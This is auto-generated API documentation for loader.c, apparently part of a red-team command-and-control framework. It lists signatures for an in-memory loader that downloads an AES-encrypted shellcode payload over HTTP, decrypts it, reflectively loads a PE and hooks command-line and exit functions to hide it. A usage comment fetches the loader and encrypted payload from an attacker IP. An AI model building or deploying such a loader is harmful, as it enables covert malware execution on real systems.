# `loader.c`

> Source: [loader.c:1](../../loader.c#L1) | language `c` | coverage 20.0% | [API index](../index.md)

## Contents

- **Structs:** [`DATA`](#data), [`_BASE_RELOCATION_ENTRY`](#_base_relocation_entry), [`_MODULEINFO`](#_moduleinfo)
- **Type Aliases:** [`12`](#12), [`NTSTATUS`](#ntstatus), [`lpBaseOfDll`](#lpbaseofdll), [`HCRYPTPROV`](#hcryptprov), [`HCRYPTHASH`](#hcrypthash), [`HCRYPTKEY`](#hcryptkey), [`HINTERNET`](#hinternet), [`ALG_ID`](#alg_id), [`INTERNET_PORT`](#internet_port)
- **Functions:** [`hookGetCommandLineW`](#hookgetcommandlinew), [`hookGetCommandLineA`](#hookgetcommandlinea), [`hook__p___argv`](#hook__p___argv), [`hook__p___wargv`](#hook__p___wargv), [`hook__p___argc`](#hook__p___argc), [`hook__wgetmainargs`](#hook__wgetmainargs), [`hook__getmainargs`](#hook__getmainargs), [`hookexit`](#hookexit), [`hookExitProcess`](#hookexitprocess), [`masqueradeCmdline`](#masqueradecmdline), [`GetNTHeaders`](#getntheaders), [`GetPEDirectory`](#getpedirectory), [`RepairIAT`](#repairiat), [`my_stricmp`](#my_stricmp), [`PELoader`](#peloader), [`GetData`](#getdata), [`DecryptAES`](#decryptaes), [`go`](#go)
- **Macros:** [`WIN32_LEAN_AND_MEAN`](#win32_lean_and_mean), [`NT_SUCCESS`](#nt_success), [`NtCurrentProcess`](#ntcurrentprocess), [`PROV_RSA_AES`](#prov_rsa_aes), [`CRYPT_VERIFYCONTEXT`](#crypt_verifycontext), [`CALG_SHA_256`](#calg_sha_256), [`CALG_AES_256`](#calg_aes_256), [`WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`](#winhttp_access_type_default_proxy), [`WINHTTP_NO_PROXY_NAME`](#winhttp_no_proxy_name), [`WINHTTP_NO_PROXY_BYPASS`](#winhttp_no_proxy_bypass), [`WINHTTP_NO_REFERER`](#winhttp_no_referer), [`WINHTTP_DEFAULT_ACCEPT_TYPES`](#winhttp_default_accept_types), [`WINHTTP_NO_ADDITIONAL_HEADERS`](#winhttp_no_additional_headers), [`WINHTTP_NO_REQUEST_DATA`](#winhttp_no_request_data)
- **Variables:** [`__imp_LoadLibraryA`](#__imp_loadlibrarya), [`__imp_GetProcAddress`](#__imp_getprocaddress)

## Type Diagram

```mermaid
classDiagram
    direction LR
    class DATA
    <<struct>> DATA
    class 12
    <<type_alias>> 12
    class _BASE_RELOCATION_ENTRY
    <<struct>> _BASE_RELOCATION_ENTRY
    class NTSTATUS
    <<type_alias>> NTSTATUS
    class lpBaseOfDll
    <<type_alias>> lpBaseOfDll
    class _MODULEINFO
    <<struct>> _MODULEINFO
    class HCRYPTPROV
    <<type_alias>> HCRYPTPROV
    class HCRYPTHASH
    <<type_alias>> HCRYPTHASH
    class HCRYPTKEY
    <<type_alias>> HCRYPTKEY
    class HINTERNET
    <<type_alias>> HINTERNET
    class ALG_ID
    <<type_alias>> ALG_ID
    class INTERNET_PORT
    <<type_alias>> INTERNET_PORT
```

## Call Graph

Solid arrows stay in this module, dashed arrows leave it.

```mermaid
flowchart LR
    n_loader_c__hookExitProcess(["hookExitProcess"])
    n_loader_c__hookexit(["hookexit"])
    n_loader_c__GetPEDirectory(["GetPEDirectory"])
    n_loader_c__GetNTHeaders(["GetNTHeaders"])
    n_loader_c__RepairIAT(["RepairIAT"])
    n_loader_c__my_stricmp_524(["my_stricmp"])
    n_loader_c__PELoader(["PELoader"])
    n_loader_c__NTSTATUS(["NTSTATUS"])
    n_loader_c__NtCurrentProcess(["NtCurrentProcess"])
    n_loader_c__masqueradeCmdline(["masqueradeCmdline"])
    n_loader_c__GetData(["GetData"])
    n_loader_c__HINTERNET(["HINTERNET"])
    n_loader_c__go(["go"])
    n_loader_c__DecryptAES(["DecryptAES"])
    n_loader_fluc_c__BOOL["loader_fluc.BOOL"]
    n_loader_fluc_c__LPVOID["loader_fluc.LPVOID"]
    n_desktop_vnc_c__BeaconPrintf["desktop_vnc.BeaconPrintf"]
    n_loader_fluc_c__HANDLE["loader_fluc.HANDLE"]
    n_loader_c__hookExitProcess --> n_loader_c__hookexit
    n_loader_c__GetPEDirectory --> n_loader_c__GetNTHeaders
    n_loader_c__RepairIAT --> n_loader_c__GetPEDirectory
    n_loader_c__RepairIAT --> n_loader_c__my_stricmp_524
    n_loader_c__PELoader --> n_loader_c__GetNTHeaders
    n_loader_c__PELoader --> n_loader_c__GetPEDirectory
    n_loader_c__PELoader --> n_loader_c__NTSTATUS
    n_loader_c__PELoader --> n_loader_c__NtCurrentProcess
    n_loader_c__PELoader --> n_loader_c__RepairIAT
    n_loader_c__PELoader --> n_loader_c__masqueradeCmdline
    n_loader_c__GetData --> n_loader_c__HINTERNET
    n_loader_c__go --> n_loader_c__DecryptAES
    n_loader_c__go --> n_loader_c__GetData
    n_loader_c__go --> n_loader_c__PELoader
    n_loader_c__masqueradeCmdline -.-> n_loader_fluc_c__BOOL
    n_loader_c__masqueradeCmdline -.-> n_loader_fluc_c__LPVOID
    n_loader_c__PELoader -.-> n_desktop_vnc_c__BeaconPrintf
    n_loader_c__PELoader -.-> n_loader_fluc_c__BOOL
    n_loader_c__PELoader -.-> n_loader_fluc_c__HANDLE
    n_loader_c__PELoader -.-> n_loader_fluc_c__LPVOID
    n_loader_c__GetData -.-> n_desktop_vnc_c__BeaconPrintf
    n_loader_c__GetData -.-> n_loader_fluc_c__BOOL
    n_loader_c__GetData -.-> n_loader_fluc_c__LPVOID
    n_loader_c__DecryptAES -.-> n_desktop_vnc_c__BeaconPrintf
```

## Structs

<a id="data"></a>

### `DATA`

`struct` | [loader.c:27](../../loader.c#L27)

```c
typedef struct
```

TIPOS MANUALES

---

<a id="_base_relocation_entry"></a>

### `_BASE_RELOCATION_ENTRY`

`struct` | [loader.c:32](../../loader.c#L32)

```c
typedef struct _BASE_RELOCATION_ENTRY
```

---

<a id="_moduleinfo"></a>

### `_MODULEINFO`

`struct` | [loader.c:44](../../loader.c#L44)

```c
typedef struct _MODULEINFO
```

---

## Type Aliases

<a id="12"></a>

### `12`

`type_alias` | [loader.c:31](../../loader.c#L31)

```c
typedef struct _BASE_RELOCATION_ENTRY { WORD Offset : 12;
```

---

<a id="ntstatus"></a>

### `NTSTATUS`

`type_alias` | [loader.c:36](../../loader.c#L36)

```c
typedef LONG NTSTATUS;
```

---

<a id="lpbaseofdll"></a>

### `lpBaseOfDll`

`type_alias` | [loader.c:43](../../loader.c#L43)

```c
typedef struct _MODULEINFO { LPVOID lpBaseOfDll;
```

define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)

---

<a id="hcryptprov"></a>

### `HCRYPTPROV`

`type_alias` | [loader.c:49](../../loader.c#L49)

```c
typedef ULONG_PTR HCRYPTPROV;
```

---

<a id="hcrypthash"></a>

### `HCRYPTHASH`

`type_alias` | [loader.c:51](../../loader.c#L51)

```c
typedef ULONG_PTR HCRYPTHASH;
```

---

<a id="hcryptkey"></a>

### `HCRYPTKEY`

`type_alias` | [loader.c:52](../../loader.c#L52)

```c
typedef ULONG_PTR HCRYPTKEY;
```

---

<a id="hinternet"></a>

### `HINTERNET`

`type_alias` | [loader.c:53](../../loader.c#L53)

```c
typedef void* HINTERNET;
```

---

<a id="alg_id"></a>

### `ALG_ID`

`type_alias` | [loader.c:54](../../loader.c#L54)

```c
typedef WORD ALG_ID;
```

---

<a id="internet_port"></a>

### `INTERNET_PORT`

`type_alias` | [loader.c:55](../../loader.c#L55)

```c
typedef WORD INTERNET_PORT;
```

---

## Functions

<a id="hookgetcommandlinew"></a>

### `hookGetCommandLineW`

`function` | [loader.c:312](../../loader.c#L312)

```c
LPWSTR hookGetCommandLineW()
```

HOOKS

**Returns:** `LPWSTR`

---

<a id="hookgetcommandlinea"></a>

### `hookGetCommandLineA`

`function` | [loader.c:313](../../loader.c#L313)

```c
LPSTR hookGetCommandLineA()
```

**Returns:** `LPSTR`

---

<a id="hook__p___argv"></a>

### `hook__p___argv`

`function` | [loader.c:314](../../loader.c#L314)

```c
char*** __cdecl hook__p___argv(void)
```

**Returns:** `char*** __cdecl`

---

<a id="hook__p___wargv"></a>

### `hook__p___wargv`

`function` | [loader.c:315](../../loader.c#L315)

```c
wchar_t*** __cdecl hook__p___wargv(void)
```

**Returns:** `wchar_t*** __cdecl`

---

<a id="hook__p___argc"></a>

### `hook__p___argc`

`function` | [loader.c:316](../../loader.c#L316)

```c
int* __cdecl hook__p___argc(void)
```

**Returns:** `int* __cdecl`

---

<a id="hook__wgetmainargs"></a>

### `hook__wgetmainargs`

`function` | [loader.c:318](../../loader.c#L318)

```c
int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless)
```

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `_Argc` | `int*` |  |  |
| `_Argv` | `wchar_t***` |  |  |
| `_Env` | `wchar_t***` |  |  |
| `_useless_` | `int` |  |  |
| `_useless` | `void*` |  |  |

**Returns:** `int`

---

<a id="hook__getmainargs"></a>

### `hook__getmainargs`

`function` | [loader.c:324](../../loader.c#L324)

```c
int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless)
```

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `_Argc` | `int*` |  |  |
| `_Argv` | `char***` |  |  |
| `_Env` | `char***` |  |  |
| `_useless_` | `int` |  |  |
| `_useless` | `void*` |  |  |

**Returns:** `int`

---

<a id="hookexit"></a>

### `hookexit`

`function` | [loader.c:330](../../loader.c#L330)

```c
int __cdecl hookexit(int status)
```

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `status` | `int` |  |  |

**Returns:** `int __cdecl`

*Called by:* [`hookExitProcess`](#hookexitprocess)

---

<a id="hookexitprocess"></a>

### `hookExitProcess`

`function` | [loader.c:341](../../loader.c#L341)

```c
void __stdcall hookExitProcess(UINT statuscode)
```

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `statuscode` | `UINT` |  |  |

**Returns:** `void __stdcall`

*Calls:* [`hookexit`](#hookexit)

---

<a id="masqueradecmdline"></a>

### `masqueradeCmdline`

`function` | [loader.c:348](../../loader.c#L348)

```c
void masqueradeCmdline()
```

MASCARADA

*Calls:* [`BOOL`](loader_fluc.c.md#bool), [`LPVOID`](loader_fluc.c.md#lpvoid)

*Called by:* [`PELoader`](#peloader)

---

<a id="getntheaders"></a>

### `GetNTHeaders`

`function` | [loader.c:445](../../loader.c#L445)

```c
char* GetNTHeaders(char* pe_buffer)
```

PE UTILS (SIN CAMBIOS NECESARIOS)

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `pe_buffer` | `char*` |  |  |

**Returns:** `char*`

*Called by:* [`GetPEDirectory`](#getpedirectory), [`PELoader`](#peloader)

---

<a id="getpedirectory"></a>

### `GetPEDirectory`

`function` | [loader.c:457](../../loader.c#L457)

```c
IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)
```

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `pe_buffer` | `PVOID` |  |  |
| `dir_id` | `size_t` |  |  |

**Returns:** `IMAGE_DATA_DIRECTORY*`

*Calls:* [`GetNTHeaders`](#getntheaders)

*Called by:* [`PELoader`](#peloader), [`RepairIAT`](#repairiat)

---

<a id="repairiat"></a>

### `RepairIAT`

`function` | [loader.c:467](../../loader.c#L467)

```c
BOOL RepairIAT(PVOID modulePtr)
```

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `modulePtr` | `PVOID` |  |  |

**Returns:** `BOOL`

*Calls:* [`GetPEDirectory`](#getpedirectory), [`my_stricmp`](#my_stricmp)

*Called by:* [`PELoader`](#peloader)

---

<a id="my_stricmp"></a>

### `my_stricmp`

`function` | [loader.c:524](../../loader.c#L524)

```c
my_stricmp(func_name, "exit") == 0 || my_stricmp(func_name, "_Exit") == 0 || ...
```

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `exit` |  |  |  |

*Called by:* [`go`](getsystem.c.md#go), [`RepairIAT`](#repairiat), [`go`](sudo.c.md#go)

---

<a id="peloader"></a>

### `PELoader`

`function` | [loader.c:592](../../loader.c#L592)

```c
void PELoader(char* data, DWORD datasize)
```

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `data` | `char*` |  |  |
| `datasize` | `DWORD` |  |  |

*Calls:* [`BeaconPrintf`](desktop_vnc.c.md#beaconprintf), [`GetNTHeaders`](#getntheaders), [`GetPEDirectory`](#getpedirectory), [`NTSTATUS`](#ntstatus), [`NtCurrentProcess`](#ntcurrentprocess), [`RepairIAT`](#repairiat), [`masqueradeCmdline`](#masqueradecmdline), [`BOOL`](loader_fluc.c.md#bool), [`HANDLE`](loader_fluc.c.md#handle), [`LPVOID`](loader_fluc.c.md#lpvoid)

*Called by:* [`go`](#go)

---

<a id="getdata"></a>

### `GetData`

`function` | [loader.c:761](../../loader.c#L761)

```c
DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource, LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD), BOOL (WINAPI *pVirtualFree_fn)(LPVOID, SIZE_T, DWORD))
```

DESCARGA

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `whost` | `wchar_t*` |  |  |
| `port` | `DWORD` |  |  |
| `wresource` | `wchar_t*` |  |  |
| `DWORD` | `LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, )` |  |  |
| `DWORD` | `BOOL (WINAPI *pVirtualFree_fn)(LPVOID, SIZE_T, )` |  |  |

**Returns:** `DATA`

*Calls:* [`BeaconPrintf`](desktop_vnc.c.md#beaconprintf), [`HINTERNET`](#hinternet), [`BOOL`](loader_fluc.c.md#bool), [`LPVOID`](loader_fluc.c.md#lpvoid)

*Called by:* [`go`](#go)

---

<a id="decryptaes"></a>

### `DecryptAES`

`function` | [loader.c:954](../../loader.c#L954)

```c
void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen)
```

AES DECRYPT

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `shellcode` | `char*` |  |  |
| `shellcodeLen` | `DWORD` |  |  |
| `key` | `char*` |  |  |
| `keyLen` | `DWORD` |  |  |

*Calls:* [`BeaconPrintf`](desktop_vnc.c.md#beaconprintf), [`BOOL`](loader_fluc.c.md#bool)

*Called by:* [`go`](#go)

---

<a id="go"></a>

### `go`

`function` | [loader.c:1023](../../loader.c#L1023)

```c
void go(char *args, int alen)
```

FUNCIÓN PRINCIPAL BOF

**Parameters**

| Name | Type | Default | Description |
|---|---|---|---|
| `args` | `char *` |  |  |
| `alen` | `int` |  |  |

*Calls:* [`BeaconPrintf`](desktop_vnc.c.md#beaconprintf), [`DecryptAES`](#decryptaes), [`GetData`](#getdata), [`PELoader`](#peloader), [`BOOL`](loader_fluc.c.md#bool), [`LPVOID`](loader_fluc.c.md#lpvoid)

---

## Macros

<a id="win32_lean_and_mean"></a>

### `WIN32_LEAN_AND_MEAN`

`macro` | [loader.c:12](../../loader.c#L12)

```c
#define WIN32_LEAN_AND_MEAN
```

This file is part of Black Basalt Beacon / LazyOwn.

SPDX-License-Identifier: LicenseRef-AGPL-NOAI-1.0

Copyright (c) LazyOwn RedTeam 2025. All rights reserved.

Licensed under the AGPLv3 plus the NOAI terms of the
AGPLv3 + NO ANTHROPIC + NO OPENAI + NO GOOGLE + NO XAI
License (AGPL-NOAI-1.0). See the LICENSE file in this
repository for the complete terms.

---

<a id="nt_success"></a>

### `NT_SUCCESS`

`macro` | [loader.c:39](../../loader.c#L39)

```c
#define NT_SUCCESS(Status)
```

---

<a id="ntcurrentprocess"></a>

### `NtCurrentProcess`

`macro` | [loader.c:42](../../loader.c#L42)

```c
#define NtCurrentProcess()
```

*Called by:* [`PELoader`](#peloader)

---

<a id="prov_rsa_aes"></a>

### `PROV_RSA_AES`

`macro` | [loader.c:57](../../loader.c#L57)

```c
#define PROV_RSA_AES
```

---

<a id="crypt_verifycontext"></a>

### `CRYPT_VERIFYCONTEXT`

`macro` | [loader.c:58](../../loader.c#L58)

```c
#define CRYPT_VERIFYCONTEXT
```

---

<a id="calg_sha_256"></a>

### `CALG_SHA_256`

`macro` | [loader.c:59](../../loader.c#L59)

```c
#define CALG_SHA_256
```

---

<a id="calg_aes_256"></a>

### `CALG_AES_256`

`macro` | [loader.c:60](../../loader.c#L60)

```c
#define CALG_AES_256
```

---

<a id="winhttp_access_type_default_proxy"></a>

### `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`

`macro` | [loader.c:62](../../loader.c#L62)

```c
#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY
```

---

<a id="winhttp_no_proxy_name"></a>

### `WINHTTP_NO_PROXY_NAME`

`macro` | [loader.c:63](../../loader.c#L63)

```c
#define WINHTTP_NO_PROXY_NAME
```

---

<a id="winhttp_no_proxy_bypass"></a>

### `WINHTTP_NO_PROXY_BYPASS`

`macro` | [loader.c:64](../../loader.c#L64)

```c
#define WINHTTP_NO_PROXY_BYPASS
```

---

<a id="winhttp_no_referer"></a>

### `WINHTTP_NO_REFERER`

`macro` | [loader.c:65](../../loader.c#L65)

```c
#define WINHTTP_NO_REFERER
```

---

<a id="winhttp_default_accept_types"></a>

### `WINHTTP_DEFAULT_ACCEPT_TYPES`

`macro` | [loader.c:66](../../loader.c#L66)

```c
#define WINHTTP_DEFAULT_ACCEPT_TYPES
```

---

<a id="winhttp_no_additional_headers"></a>

### `WINHTTP_NO_ADDITIONAL_HEADERS`

`macro` | [loader.c:67](../../loader.c#L67)

```c
#define WINHTTP_NO_ADDITIONAL_HEADERS
```

---

<a id="winhttp_no_request_data"></a>

### `WINHTTP_NO_REQUEST_DATA`

`macro` | [loader.c:68](../../loader.c#L68)

```c
#define WINHTTP_NO_REQUEST_DATA
```

---

## Variables

<a id="__imp_loadlibrarya"></a>

### `__imp_LoadLibraryA`

`variable` `extern` | [loader.c:21](../../loader.c#L21)

```c
extern PVOID __imp_LoadLibraryA;
```

Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin ================================= ================================ IMPORTS DIRECTOS

---

<a id="__imp_getprocaddress"></a>

### `__imp_GetProcAddress`

`variable` `extern` | [loader.c:22](../../loader.c#L22)

```c
extern PVOID __imp_GetProcAddress;
```

---
